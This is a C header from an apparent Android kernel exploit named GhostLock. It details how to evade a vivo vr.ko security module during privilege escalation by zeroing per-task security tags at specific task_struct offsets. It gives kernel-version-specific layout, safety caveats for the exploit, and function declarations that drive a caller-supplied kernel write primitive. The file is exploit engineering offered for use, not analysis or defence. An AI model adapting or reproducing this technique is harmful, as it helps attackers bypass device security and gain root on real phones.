/* GhostLock — the vivo vr.ko per-task tag clear, one shared policy.
 *
 * Two code paths must untag the victim task before it changes credentials:
 * the GhostLock backend (C++, stage W2b) and the timer tool (CVE-2026-98260,
 * standalone C). The module's cred hook evaluates a credential only when tag
 * A is already 0, so an already-tagged task keeps both tags, and its next
 * syscall return with euid or fsuid 0 is killed by the sys_exit rule. Only
 * the exploit's own write can clear the tags; the policy and the target
 * addresses live here once, and each caller supplies its own 8-byte
 * zero-write vehicle (the route's attack_write, or the timer's plant).
 *
 * Layout (PD2507 6.6.127, from BTF; the 6.1 tree the backend was ported from
 * keeps the same bytes):
 *   task+0x00  thread_info.flags   tag A at +0x6, and the 0x400 syscall
 *                                  tracepoint bit in the same word
 *   task+0x28  thread_info.cpu     the 8-byte window that carries tag B
 *                                  starts here; cpu is repaired by the wake
 *   task+0x2c  tag B (padding)     never write at +0x2c itself: that window
 *                                  would reach __state at +0x30
 *
 * No 5.x direction: on 5.10, +0x28 is thread_info.scs_sp, and zeroing it
 * panics a CONFIG_SHADOW_CALL_STACK kernel. Auto clears only when a vr
 * module is loaded AND the profile's kernel major is >= 6.
 *
 * There is no read-back: neither write vehicle can verify a zero landed. A
 * partial result is the fatal (0,1) state, so a caller that sees any failure
 * must not release the task into a syscall return. */

#ifndef GHOSTLOCK_VRKO_TAG_H
#define GHOSTLOCK_VRKO_TAG_H

#include <stdio.h>

#ifdef __cplusplus
extern "C" {
#endif

/* The numeric values match config::VrKoMode; runtime_config.h asserts it. */
enum {
    VRKO_MODE_AUTO = 0,
    VRKO_MODE_ON = 1,
    VRKO_MODE_OFF = 2
};

struct vrko_probe {
    int readable;  /* /proc/modules was opened */
    int present;   /* a vr module is loaded (unreadable => assumed loaded) */
    char name[64]; /* the module's /proc/modules name, path-safe bytes only */
};

struct vrko_decision {
    int clear;         /* effective */
    int recommended;   /* present && major >= 6 */
    int major;
    const char *reason; /* "auto-no-module" | "auto-kernel-major" |
                           "auto-recommended" | "user-on" | "user-off" */
};

struct vrko_targets {
    unsigned long long flags_word; /* task + 0x0   */
    unsigned long long tag_b_word; /* (task + 0x2c) & ~7 */
};

enum {
    VRKO_CLEAR_OK = 0,
    VRKO_CLEAR_FLAGS_FAILED = 1,
    VRKO_CLEAR_TAGB_FAILED = 2
};

/* Lenient tri-state: on/1/true and off/0/false are explicit; anything else
 * (including NULL) is Auto. */
int vrko_mode_parse(const char *s);
const char *vrko_mode_name(int mode);

/* "6.6.127-android15-…" -> 6; a non-numeric prefix (or NULL) -> 0. */
int vrko_major_from_release(const char *release);

/* Scan an open /proc/modules stream for the first vr* module. The caller
 * owns `present` (scan only raises it) and `readable`. */
void vrko_scan_modules(FILE *f, struct vrko_probe *p);

/* Open /proc/modules; an open failure means readable=0 and present=1. */
void vrko_probe_modules(struct vrko_probe *p);

/* User choice against the recommendation. On/Off are final. */
struct vrko_decision vrko_decide(int mode, int major, const struct vrko_probe *p);

/* The two 8-byte zero-write targets for a task. */
void vrko_plan(unsigned long long task, struct vrko_targets *t);

/* Write flags_word first, then tag_b_word; stop at the first failure.
 * write_zero returns 0 on success, non-zero on failure. `what` is a
 * caller-facing label ("VR: flags+tagA" / "VR: tagB"). */
int vrko_clear(const struct vrko_targets *t,
               int (*write_zero)(void *ctx, unsigned long long addr, const char *what),
               void *ctx);

#ifdef __cplusplus
}
#endif

#endif
